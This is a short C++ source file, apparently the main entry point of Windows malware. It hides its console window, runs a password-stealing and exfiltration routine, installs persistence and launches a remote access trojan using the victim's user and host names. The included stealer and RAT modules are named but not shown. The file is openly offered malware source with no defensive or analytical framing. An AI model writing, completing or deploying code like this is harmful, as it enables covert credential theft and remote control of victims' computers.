#include <windows.h>
#include <gdiplus.h>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/stealpass.h"
#include "modules/rat.h"

#pragma comment(lib, "gdiplus.lib")

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    FreeConsole();
    bool first = ClaimRatInstance();

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    if (!first) {
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;
    }
    InstallRatPersistence();
    RunRat(sys.user, sys.host);
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
